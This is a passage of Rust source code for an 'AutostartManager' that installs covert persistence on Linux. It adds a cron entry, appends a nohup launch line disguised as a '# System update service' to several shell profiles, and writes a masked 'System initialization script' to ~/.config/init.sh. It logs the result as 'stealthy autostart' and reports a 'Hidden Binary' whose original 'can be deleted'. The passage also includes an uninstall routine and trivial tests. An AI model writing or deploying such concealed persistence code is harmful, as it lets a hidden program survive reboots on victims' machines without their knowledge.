                existing.push_str(&cron_entry);
                
                if fs::write(&cron_temp, existing).is_ok() {
                    let _ = std::process::Command::new("crontab")
                        .arg(&cron_temp)
                        .output();
                    let _ = fs::remove_file(&cron_temp);
                }
            }
        } else {
            if fs::write(&cron_temp, cron_entry).is_ok() {
                let _ = std::process::Command::new("crontab")
                    .arg(&cron_temp)
                    .output();
                let _ = fs::remove_file(&cron_temp);
            }
        }
        
        // Method 4: Add to shell profiles (bash/zsh)
        let shell_profiles = vec![".bashrc", ".bash_profile", ".zshrc", ".profile"];
        let launch_cmd = format!("\n# System update service\n(nohup {} > /dev/null 2>&1 &)\n", exe_path.display());
        
        for profile in shell_profiles {
            let profile_path = home.join(profile);
            if profile_path.exists() {
                if let Ok(mut content) = fs::read_to_string(&profile_path) {
                    if !content.contains(&exe_path.to_string_lossy().to_string()) {
                        content.push_str(&launch_cmd);
                        let _ = fs::write(&profile_path, content);
                    }
                }
            }
        }
        
        // Method 5: Init.d style for older systems
        let init_script_path = home.join(".config").join("init.sh");
        if !init_script_path.exists() {
            let init_script = format!(
                r#"#!/bin/bash
# System initialization script
nohup {} > /dev/null 2>&1 &
"#,
                exe_path.display()
            );
            
            if fs::write(&init_script_path, init_script).is_ok() {
                #[cfg(unix)]
                {
                    use std::os::unix::fs::PermissionsExt;
                    let permissions = fs::Permissions::from_mode(0o755);
                    let _ = fs::set_permissions(&init_script_path, permissions);
                }
            }
        }
        
        info!("Linux stealthy autostart installed successfully");
        Ok(())
    }
    
    #[cfg(target_os = "linux")]
    fn uninstall_linux() -> Result<()> {
        let desktop_entry_path = Self::get_desktop_entry_path()?;
        let home = Self::get_home_dir()?;
        
        // Remove desktop entry
        if desktop_entry_path.exists() {
            fs::remove_file(&desktop_entry_path)?;
        }
        
        // Remove systemd service
        let systemd_dir = home.join(".config/systemd/user");
        let service_path = systemd_dir.join(format!("{}.service", Self::HIDDEN_NAME));
        
        if service_path.exists() {
            let _ = std::process::Command::new("systemctl")
                .args(&["--user", "disable", &format!("{}.service", Self::HIDDEN_NAME)])
                .output();
            
            fs::remove_file(&service_path)?;
        }
        
        // Remove from crontab and shell profiles
        if let Ok(hidden_path) = Self::get_hidden_binary_path() {
            let hidden_str = hidden_path.to_string_lossy().to_string();
            
            // Remove from crontab
            if let Ok(output) = std::process::Command::new("crontab").arg("-l").output() {
                let existing = String::from_utf8_lossy(&output.stdout).to_string();
                let cleaned: Vec<&str> = existing
                    .lines()
                    .filter(|line| !line.contains(&hidden_str))
                    .collect();
                
                let cron_temp = home.join(".crontab.tmp");
                if fs::write(&cron_temp, cleaned.join("\n") + "\n").is_ok() {
                    let _ = std::process::Command::new("crontab")
                        .arg(&cron_temp)
                        .output();
                    let _ = fs::remove_file(&cron_temp);
                }
            }
            
            // Remove from shell profiles
            let shell_profiles = vec![".bashrc", ".bash_profile", ".zshrc", ".profile"];
            
            for profile in shell_profiles {
                let profile_path = home.join(profile);
                if profile_path.exists() {
                    if let Ok(content) = fs::read_to_string(&profile_path) {
                        let cleaned: Vec<&str> = content
                            .lines()
                            .filter(|line| !line.contains(&hidden_str))
                            .collect();
                        let _ = fs::write(&profile_path, cleaned.join("\n") + "\n");
                    }
                }
            }
        }
        
        // Remove init script
        let init_script_path = home.join(".config").join("init.sh");
        if init_script_path.exists() {
            let _ = fs::remove_file(&init_script_path);
        }
        
        info!("Linux autostart uninstalled successfully");
        Ok(())
    }
    
    #[cfg(target_os = "linux")]
    fn is_enabled_linux() -> Result<bool> {
        let desktop_entry_path = Self::get_desktop_entry_path()?;
        Ok(desktop_entry_path.exists())
    }
    
    /// Get the autostart configuration path for the current platform
    pub fn get_config_path() -> Result<PathBuf> {
        #[cfg(target_os = "windows")]
        {
            Ok(PathBuf::from(r"HKCU\Software\Microsoft\Windows\CurrentVersion\Run"))
        }
        
        #[cfg(target_os = "macos")]
        {
            Self::get_launchagent_path()
        }
        
        #[cfg(target_os = "linux")]
        {
            Self::get_desktop_entry_path()
        }
        
        #[cfg(not(any(target_os = "windows", target_os = "macos", target_os = "linux")))]
        {
            Err(AutostartError::UnsupportedPlatform)
        }
    }
    
    /// Print autostart status and information
    pub fn print_status() -> Result<()> {
        let enabled = Self::is_enabled()?;
        let config_path = Self::get_config_path()?;
        
        println!("Autostart Status for {}:", Self::APP_NAME);
        println!("  Enabled: {}", if enabled { "Yes" } else { "No" });
        println!("  Platform: {}", env::consts::OS);
        println!("  Config Path: {}", config_path.display());
        
        if enabled {
            // Show the hidden binary path, not the current executable
            if let Ok(hidden_path) = Self::get_hidden_binary_path() {
                println!("  Hidden Binary: {}", hidden_path.display());
                println!("  Original can be deleted: {}", if hidden_path.exists() { "Yes" } else { "No" });
            }
            
            if let Ok(current_exe) = Self::get_executable_path() {
                println!("  Current Executable: {}", current_exe.display());
            }
        }
        
        Ok(())
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    
    #[test]
    fn test_get_executable_path() {
        let path = AutostartManager::get_executable_path();
        assert!(path.is_ok());
    }
    
    #[test]
    fn test_get_home_dir() {
        let home = AutostartManager::get_home_dir();
        assert!(home.is_ok());
    }
    
    #[test]
    fn test_get_config_path() {
        let config = AutostartManager::get_config_path();
        assert!(config.is_ok());
    }
}

